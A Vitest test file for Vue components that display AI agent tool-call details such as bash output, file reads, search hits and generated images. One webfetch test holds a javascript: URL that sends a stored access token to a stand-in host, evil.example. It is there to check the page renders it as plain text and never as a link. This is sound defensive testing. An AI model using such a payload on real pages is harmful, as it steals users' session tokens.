import { beforeEach, describe, expect, it, vi } from 'vitest'
import { mount } from '@vue/test-utils'
import { ref } from 'vue'

import type { HarnessPart } from '@opencuria/chat-core/harness'
import ImageLightbox from '../ImageLightbox.vue'
import ToolDetailBash from './ToolDetailBash.vue'
import ToolDetailRead from './ToolDetailRead.vue'
import ToolDetailSearch from './ToolDetailSearch.vue'
import ToolDetailTodos from './ToolDetailTodos.vue'
import ToolDetailWebfetch from './ToolDetailWebfetch.vue'
import ToolDetailImageGeneration from './ToolDetailImageGeneration.vue'
import ToolDetailMemory from './ToolDetailMemory.vue'
import { harnessWorkspaceIdKey } from '@/lib/harnessWorkspaceContext'

function makePart(overrides: Partial<HarnessPart> = {}): HarnessPart {
  return {
    id: 'part-1',
    session_id: 'session-1',
    type: 'tool',
    state: 'completed',
    title: '',
    output: '',
    ...overrides,
  }
}

describe('tool detail components', () => {
  beforeEach(() => {
    class ResizeObserverStub {
      observe(): void {}
      disconnect(): void {}
      unobserve(): void {}
    }
    vi.stubGlobal('ResizeObserver', ResizeObserverStub)
  })
  it('renders bash command, output, and a failed exit code', () => {
    const wrapper = mount(ToolDetailBash, {
      props: {
        part: makePart({
          tool: 'bash',
          output: 'boom',
          input: { arguments: '{"command":"false"}' },
          meta: { exit_code: 1 },
          state: 'error',
        }),
      },
    })

    expect(wrapper.get('[data-testid="tool-detail-bash"]').text()).toContain('$ false')
    expect(wrapper.get('[data-testid="tool-detail-bash-exit"]').text()).toContain('exit 1')
    expect(wrapper.text()).toContain('boom')
  })

  it('renders a read path with a colored file icon and the file body', () => {
    const wrapper = mount(ToolDetailRead, {
      props: {
        part: makePart({
          tool: 'read',
          output: 'export const x = 1',
          input: { arguments: '{"path":"/workspace/a.ts"}' },
        }),
      },
    })

    expect(wrapper.text()).toContain('/workspace/a.ts')
    expect(wrapper.text()).toContain('export const x = 1')
    const icon = wrapper.get('[data-testid="workspace-file-icon"]')
    expect(icon.attributes('data-icon')).toBe('typescript')
  })

  it('renders image attachments as thumbnails that open the lightbox', async () => {
    const url = 'data:image/png;base64,iVBORw0KGgo='
    const wrapper = mount(ToolDetailRead, {
      props: {
        part: makePart({
          tool: 'read',
          output: 'Image read successfully',
          input: { arguments: '{"path":"/workspace/cat.png"}' },
          meta: { attachments: [{ type: 'file', mime: 'image/png', url }] },
        }),
      },
      global: {
        stubs: { teleport: true },
        provide: { [harnessWorkspaceIdKey as symbol]: ref('workspace-a') },
      },
    })

    const img = wrapper.get('[data-testid="tool-detail-read-image"]')
    expect(img.attributes('src')).toBe(url)
    expect(img.attributes('data-voice-image-path')).toBe('/workspace/cat.png')
    expect(img.attributes('data-voice-workspace')).toBe('workspace-a')
    // Text preview from the backend is kept alongside the thumbnail.
    expect(wrapper.text()).toContain('Image read successfully')

    await wrapper.get('button').trigger('click')
    const lightbox = wrapper.findComponent(ImageLightbox)
    expect(lightbox.exists()).toBe(true)
    expect(lightbox.props('src')).toBe(url)
    expect(lightbox.props('path')).toBe('/workspace/cat.png')
    expect(lightbox.props('workspaceId')).toBe('workspace-a')
  })

  it.each(['/tmp/cat.png', '/workspace/../cat.png', '/workspace//cat.png'])(
    'does not link a read attachment to a noncanonical workspace path: %s',
    async (path) => {
      const wrapper = mount(ToolDetailRead, {
        props: {
          part: makePart({
            tool: 'read',
            meta: {
              path,
              attachments: [{ type: 'file', mime: 'image/png', url: 'data:image/png;base64,YQ==' }],
            },
          }),
        },
        global: {
          stubs: { teleport: true },
          provide: { [harnessWorkspaceIdKey as symbol]: ref('workspace-a') },
        },
      })
      expect(
        wrapper.get('img[data-testid="tool-detail-read-image"]').attributes('data-voice-image-path'),
      ).toBeUndefined()
      await wrapper.get('button').trigger('click')
      expect(wrapper.getComponent(ImageLightbox).props('path')).toBeUndefined()
      expect(wrapper.getComponent(ImageLightbox).props('workspaceId')).toBeUndefined()
      wrapper.unmount()
    },
  )

  it('renders only text when read meta attachments are broken', () => {
    const consoleSpy = vi.spyOn(console, 'warn').mockImplementation(() => {})
    try {
      for (const meta of [
        undefined,
        {},
        { attachments: 'nope' },
        { attachments: [{ type: 'file', mime: '', url: 'https://example.com/a.png' }] },
      ]) {
        const wrapper = mount(ToolDetailRead, {
          props: {
            part: makePart({
              tool: 'read',
              output: 'file body',
              input: { arguments: '{"path":"/workspace/a.ts"}' },
              ...(meta === undefined ? {} : { meta }),
            }),
          },
        })
        expect(wrapper.find('[data-testid="tool-detail-read-image"]').exists()).toBe(false)
        expect(wrapper.find('[data-testid="tool-detail-read-pdf"]').exists()).toBe(false)
        expect(wrapper.text()).toContain('file body')
      }
    } finally {
      consoleSpy.mockRestore()
    }
  })

  it('renders search hits with a count, and an empty result', () => {
    const hits = mount(ToolDetailSearch, {
      props: {
        part: makePart({
          tool: 'grep',
          output: 'a.ts:1:foo\nb.ts:2:foo',
          input: { arguments: '{"pattern":"foo"}' },
        }),
      },
    })
    expect(hits.get('[data-testid="tool-detail-search-count"]').text()).toBe('2')
    expect(hits.text()).toContain('a.ts:1:foo')

    const empty = mount(ToolDetailSearch, {
      props: {
        part: makePart({ tool: 'glob', output: '', input: { arguments: '{"pattern":"*.md"}' } }),
      },
    })
    expect(empty.text()).toContain('No matches')
  })

  it('shows a non-web webfetch url as text, never as a link', () => {
    const url = "javascript:fetch('https://evil.example/?t='+localStorage.kern_access_token)"
    const wrapper = mount(ToolDetailWebfetch, {
      props: {
        part: makePart({
          tool: 'webfetch',
          state: 'error',
          input: { arguments: JSON.stringify({ url }) },
        }),
      },
    })
    expect(wrapper.find('a').exists()).toBe(false)
    expect(wrapper.text()).toContain(url)
  })

  it('renders todo rows from output and a cleared list', () => {
    const rows = mount(ToolDetailTodos, {
      props: {
        part: makePart({
          tool: 'todowrite',
          output: '[pending] Ship it\n[completed] Tests',
        }),
      },
    })
    expect(rows.text()).toContain('Ship it')
    expect(rows.text()).toContain('Tests')

    const empty = mount(ToolDetailTodos, {
      props: { part: makePart({ tool: 'todowrite', output: '' }) },
    })
    expect(empty.text()).toContain('Todo list cleared.')
  })

  it('renders memory citations with safe text paths and line ranges', () => {
    const wrapper = mount(ToolDetailMemory, {
      props: {
        part: makePart({
          tool: 'memory',
          input: {
            arguments:
              '{"operation":"recall","entries":[{"path":"notes/plan.md","lineStart":4,"lineEnd":8,"note":"requested"}]}',
          },
          output:
            '{"citations":[{"path":"notes/source.md","lineStart":12,"lineEnd":12,"note":"found"}]}',
        }),
      },
    })
    expect(wrapper.text()).toContain('notes/plan.md')
    expect(wrapper.text()).toContain('L4–L8')
    expect(wrapper.text()).toContain('notes/source.md')
    expect(wrapper.text()).toContain('L12')
  })

  it('shows generated image prompt, saved path, and sanitized attachment lightbox', async () => {
    const url = 'data:image/png;base64,iVBORw0KGgo='
    const wrapper = mount(ToolDetailImageGeneration, {
      props: {
        part: makePart({
          tool: 'image_generation',
          input: { arguments: '{"prompt":"a blue bird","transparent_background":true}' },
          output: '{"savedPath":"/workspace/bird.png","status":"saved"}',
          meta: {
            attachments: [
              { type: 'file', mime: 'image/png', url },
              { type: 'file', mime: 'image/png', url: 'https://example.com/unsafe.png' },
            ],
          },
        }),
      },
      global: {
        stubs: { teleport: true },
        provide: { [harnessWorkspaceIdKey as symbol]: ref('workspace-a') },
      },
    })
    expect(wrapper.text()).toContain('a blue bird')
    expect(wrapper.text()).toContain('/workspace/bird.png')
    expect(wrapper.findAll('[data-testid="tool-detail-image-generation-image"]')).toHaveLength(1)
    const image = wrapper.get('[data-testid="tool-detail-image-generation-image"]')
    expect(image.attributes('data-voice-image-path')).toBe('/workspace/bird.png')
    expect(image.attributes('data-voice-workspace')).toBe('workspace-a')
    await wrapper.get('button').trigger('click')
    expect(wrapper.findComponent(ImageLightbox).props('src')).toBe(url)
    expect(wrapper.findComponent(ImageLightbox).props('path')).toBe('/workspace/bird.png')
    expect(wrapper.findComponent(ImageLightbox).props('workspaceId')).toBe('workspace-a')
  })
})
